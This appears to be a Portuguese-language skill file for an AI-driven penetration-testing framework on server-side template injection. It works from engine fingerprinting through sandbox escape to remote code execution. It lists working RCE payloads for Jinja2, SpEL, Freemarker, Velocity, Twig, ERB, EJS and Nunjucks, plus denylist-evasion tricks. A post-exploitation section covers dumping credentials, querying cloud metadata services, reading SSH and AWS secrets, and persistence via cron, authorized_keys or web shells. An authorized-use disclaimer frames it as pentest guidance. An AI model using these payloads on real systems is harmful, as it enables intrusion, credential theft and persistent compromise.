---
name: ssti
description: Injecao de template server-side (Jinja, Mako, Velocity, Freemarker, Thymeleaf, Twig, Handlebars, EJS, ERB) do fingerprint de engine ao escape de sandbox e as cadeias de gadget que terminam em RCE
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Server-Side Template Injection

> Uso autorizado apenas. O que esta aqui so vale dentro do escopo e das regras de engajamento carregados em ``anubis.guard``. Alvo fora de escopo, voce para na hora.

## Quando usar
Quando o input do usuario chega numa template engine como sintaxe, e nao como dado: `{{user_input}}` no Jinja, `${user_input}` no Velocity/SpEL, `<%= user_input %>` no ERB/EJS. O final quase sempre e RCE, porque engine de template existe justamente para avaliar expressao, e a maioria delas vaza o runtime da linguagem hospedeira. A sonda de descoberta e baratissima (`{{7*7}}`); o que muda de engine para engine e a cadeia de gadget, e por isso o fingerprint sustenta todo o resto do trabalho.

## Pré-requisitos / escopo
- Engajamento com escopo e autorizacao validos (``anubis.guard.scope``). O alvo tem que estar in-scope antes de qualquer disparo.
- Sandbox ativo e proxy de evidencia de pe sempre que houver trafego HTTP.
- Perfil de ruido e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Primeiro confirmo que ha avaliacao de verdade (e nao mera reflexao), depois identifico a engine, enumero os globals que consigo alcancar e so entao monto a cadeia mais curta ate uma primitiva de shell. A fronteira entre XSS e SSTI e simples: se `{{7*7}}` volta `49`, houve avaliacao; se volta `{{7*7}}` literal, e reflexao (XSS, outro mundo). Confirme sempre com uma segunda sonda matematica (`{{7*8}}` -> `56`) para nao cair num `49` que estava hard-coded na pagina.

Comece pela sonda mais inocente possivel. Mandar `__subclasses__()` de cara enche log e dispara WAF; o `{{7*7}}` nao levanta suspeita.

### Superficie

O que chega no renderer: campo de formulario, query/path/header, cookie, variavel JSON/GraphQL, nome de arquivo e metadata em template de documento, assunto/corpo/seletor em email, endpoint de tema e widget, e Markdown/WYSIWYG renderizado por uma camada de template downstream. O padrao de codigo que abre a falha e input concatenado numa string de template antes de `render(template_str)`, em vez de passado como variavel de contexto para `render(template_obj, context)`; e tambem o recurso de "editor de template" para tenant ou admin, onde o proprio template e controlavel por quem nao devia. Engines no escopo: Jinja2/Mako/Django (Python); Velocity/Freemarker/Thymeleaf+SpEL/JSP EL (Java); Handlebars/Nunjucks/EJS/Pug (Node); ERB/Haml/Slim (Ruby); Twig/Smarty/Blade (PHP); Razor (.NET). Os alvos que mais rendem: pipeline de render de email, gerador de PDF/relatorio, editor de tema de CMS, template de payload de webhook e formatador de resposta de API que interpola string.

### Fingerprint da engine

A sonda diferencial separa as familias. A maioria avalia exatamente uma destas:

| Sonda | Renderiza | Familia |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks |
| `{{7*'7'}}` | `7777777` (Jinja) ou `49` (Twig) | separa Jinja de Twig |
| `${7*7}` | `49` | Velocity / Freemarker / SpEL / JSP EL / Thymeleaf |
| `<%= 7*7 %>` | `49` | ERB / EJS |
| `#{7*7}` | `49` | Pug / alguns contextos Ruby |

A sonda `{{7*'7'}}` e a mais util do lote: Python multiplica string por int e devolve `7777777`, enquanto Twig faz coercao numerica e devolve `49`. Isso resolve a confusao mais comum de uma vez. Sinais secundarios: nome da engine no stack trace, sintaxe de comentario (`{# #}` Jinja vs `<%# %>` ERB vs `{* *}` Smarty) e sintaxe de filtro. Sem saida refletida, confirme por tempo (sleep na linguagem hospedeira), OAST (lookup DNS do payload) ou diff de length/ETag.

### Cadeias por engine

**Jinja2 / Mako (Python).** A caminhada classica por classes: todo objeto expoe sua MRO, que leva a `object`, que expoe toda subclasse carregada no processo, inclusive `subprocess.Popen`:
```jinja
{{''.__class__.__mro__[1].__subclasses__()}}
```
Localize o indice de `Popen` ou `os._wrap_close` na lista e chame com argumento. Quando os builtins estao alcancaveis pelos globals, o caminho e bem mais curto:
```jinja
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```
Mesmo com `SandboxedEnvironment`, lookup por atributo (`|attr('__class__')`) e acesso a `request.environ` podem reintroduzir alcancabilidade. Veja primeiro se o contexto expoe `request`, `config`, `cycler`, `lipsum` ou `joiner`: qualquer um deles encurta a cadeia. `{{lipsum.__globals__.os.popen('id').read()}}` e um dos payloads mais curtos quando `lipsum` esta no contexto.

**Velocity / Freemarker / Thymeleaf (Java).** SpEL alcanca `Runtime` pelo operador de tipo `T()`. Atencao a uma pegadinha: `Runtime.exec()` devolve um `java.lang.Process` cujo `toString()` e `"Process[pid=...]"`, e nao o stdout; para ver a saida refletida voce precisa consumir o `InputStream`:
```spel
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```
A primeira forma so confirma que executou; a com Scanner esta sempre disponivel na stdlib; a com `IOUtils` e mais curta quando Apache Commons IO esta no classpath. Se precisar passar comando com espaco, use o array: `exec(new String[]{'/bin/sh','-c','id'})`, que evita o split ingenuo de argumentos. No Freemarker, o gadget canonico devolve a saida direto, se nao estiver em denylist:
```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```
Velocity em geral nao tem `$Runtime` no contexto; a via portavel e reflection na classe string a partir de qualquer objeto alcancavel:
```velocity
#set($s = "")
#set($r = $s.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null))
$r.exec("id")
```
Isso exige o `UberspectImpl` default (sem `SecureUberspector`), e vale a mesma ressalva do `Process.toString()`: para ler o stdout, embrulhe num Scanner. SSTI em Thymeleaf exige controle sobre a *fonte* do template (`templateEngine.process(userControlledString, ctx)`, ou template de email editavel por admin), e nao sobre uma variavel ligada: o binding normal do Spring MVC renderiza `${userInput}` como valor, nunca reavaliado. Confundir isso com binding normal gera falso positivo. Quando a fonte e controlavel, o fragmento de expressao pre-processado dispara: `[[${T(java.lang.Runtime).getRuntime().exec('id')}]]` ou a forma de expressao de fragmento `__${...}__::.x`.

**Smarty / Twig / Blade (PHP).** O bypass do sandbox do Twig depende da versao. O gadget historico (Twig 1.x) registrava `system` como callback de filtro e invocava:
```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```
Corrigido no Twig 2.x/3.x, onde `_self` devolve o nome do template e nao expoe mais `.env`; o bypass moderno depende das extensoes carregadas e da politica de sandbox ativa (o filtro `filter`/`map` aceitando callable arbitrario, por exemplo, abre `{{['id']|map('system')|join}}`). No Smarty, `{php}...{/php}` foi a primitiva historica (removida no Smarty 4); hoje a superficie e invocacao de metodo estatico e reflection do objeto de template (`{$smarty.template_object->smarty->...}`), ou `{if system('id')}{/if}` quando modifiers estaticos passam. Blade compila para PHP e cacheia, entao os caminhos perigosos sao de runtime: `Blade::render($userControlledString, ...)`, `Blade::compileString(...)` com input, ou um bloco `@php` composto a partir de input. Os tres sao RCE direta.

**ERB / Haml (Ruby).** Avaliacao direta; o backtick e o caminho mais curto que reflete a saida:
```erb
<%= `id` %>
<%= IO.popen('id').read %>
<%= system('id') %>
```
As duas primeiras renderizam o stdout na resposta; `system('id')` retorna true/false e imprime no stdout do *servidor*, nao no HTTP, entao serve so para confirmar execucao, nunca para ler a saida. Haml e a mesma superficie com sintaxe diferente: `#{`\`id\`#{"}"}}` e variacoes. ERB tambem aparece em `.erb` de config, em `render inline:` do Rails e em qualquer `ERB.new(user_input).result`.

**Handlebars / Nunjucks / EJS (JavaScript).** EJS avalia JS inline:
```ejs
<%= require('child_process').execSync('id').toString() %>
```
Nunjucks vai por caminhada de constructor:
```nunjucks
{{range.constructor("return require('child_process').execSync('id')")()}}
```
Handlebars em si e bem mais restrito (sem acesso direto a require), mas qualquer helper customizado que repassa argumento para `eval`, `Function` ou `child_process` reabre a superficie; e o abuso do compiler via `NoEscape`/options tambem. Prototype pollution amplifica SSTI em Node: com `Object.prototype` poluido, a logica de template pode executar um caminho que voce controla, as vezes transformando um template inofensivo em RCE.

### Bypass de sandbox e de filtro

Troque acesso direto por lookup de atributo (`{{x|attr('__class__')}}`), recupere builtin removido por class walk (`{{[].__class__.__base__.__subclasses__()}}`), monte identificador em denylist por concatenacao (`{{('__cl'+'ass__')}}`) e ache o mesmo callable por um nome alias que nao esta na denylist (`popen` vs `system` vs `check_output`). Para filtro e parser: variantes de espaco e caixa, camadas de encoding escolhidas para sobreviver ao filtro e decodificar antes do render, jogos de precedencia (`((7)*(7))`, `7**7`) e normalizacao Unicode. Repare que o token splitting estilo SQL `/**/` nao funciona no lexer do Jinja em modo de expressao, entao nao perca tempo com isso ali. Quando uma palavra inteira cai na denylist, no Jinja da pra montar o atributo via `|attr()` com string concatenada e ate via `request.args`/`request.values` para trazer o nome de fora do payload. Para avaliacao encadeada, considere pipeline multi-engine (a saida de A alimenta o template de B) e format string aplicada antes do render.

### Primitivas de RCE

Execucao direta por linguagem: Python (`os.system`, `os.popen`, `subprocess.check_output`, `__import__('os').system`), Java (`Runtime.getRuntime().exec`, `ProcessBuilder`, `freemarker.template.utility.Execute`), Ruby (backtick, `system`, `Open3.capture2`, `IO.popen`, `%x{}`), Node (`require('child_process').execSync`; `require.main.require(...)` para modulo aninhado; `process.mainModule` e a forma antiga, depreciada desde o Node 14), PHP (`system`, `passthru`, `shell_exec`, backtick, `proc_open`). Via indireta quando a direta falha: file write no webroot disparado por um request seguinte, macro inline que roda no proximo render, gadget de desserializacao invocado pelo template, ou exfiltracao DNS/HTTP quando o shell nao produz saida observavel na resposta.

### Pos-exploracao

Dump de ambiente (`env`, `os.environ`, `System.getenv`) atras de credencial e token; fetch de metadata de cloud (`http://169.254.169.254/latest/meta-data/`, e no AWS IMDSv2 o `PUT` do token antes; `http://metadata.google.internal/` com o header `Metadata-Flavor: Google`); leitura de secret no filesystem (`.env`, `.aws/credentials`, `~/.ssh/`, config de framework); movimento lateral por HTTP interno a partir do host que renderiza; e persistencia por cron, unit systemd, `authorized_keys` ou web shell. Em alvo real, pare no comando que prova o ponto e nao deixe shell plantada.

### Validacao

1. Saida avaliada para duas expressoes distintas (`{{7*7}}` -> `49`, `{{7*8}}` -> `56`) para descartar reflexao hard-coded.
2. Acesso a objeto (`{{self.__class__}}`, `${T(java.lang.Class)}`) confirmando reflection em runtime.
3. Efeito colateral observavel: lookup DNS para dominio controlado, sleep com delta mensuravel, arquivo escrito num caminho conhecido.
4. Para RCE: saida de comando capturada na resposta, arquivo escrito ou callback OAST carregando a saida.
5. Payload minimo: a expressao mais simples que chega a RCE, nao o polyglot inteiro, que so enche log e queima o vetor.

### Falsos positivos

- Sintaxe de template refletida literalmente (`{{7*7}}` renderizado como `{{7*7}}`): isso e XSS, nao SSTI.
- Sandbox onde reflection funciona mas os objetos alcancaveis nao expoem nada util (Jinja `SandboxedEnvironment` sem `request`/`config`/`lipsum`).
- Engine client-side (Vue, Angular, Mustache no browser): e injecao client-side, impacto completamente diferente.
- Gerador Markdown/static-site que templatiza so no build, sem input chegando ali em runtime.
- Saida HTML-escapada antes de exibir, mascarando avaliacao como se fosse reflexao: confirme com uma sonda numerica que nao dependa de HTML.

### Impacto

RCE no host que renderiza (o desfecho padrao), exfiltracao server-side por cadeia de gadget, roubo de credencial de cloud pelo servico de metadata, movimento lateral para servico interno alcancavel, backdoor persistente e comprometimento de build ou supply chain quando o conteudo templatizado vira artefato de build.

## Evidência a capturar
- Requisicao e resposta HTTP verbatim (o par request/response do proxy),
- PoC minimo executavel e os passos exatos de reproducao,
- Resultado observado que prova o impacto (dado vazado, execucao, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificacao OWASP e evidencia vinculada.
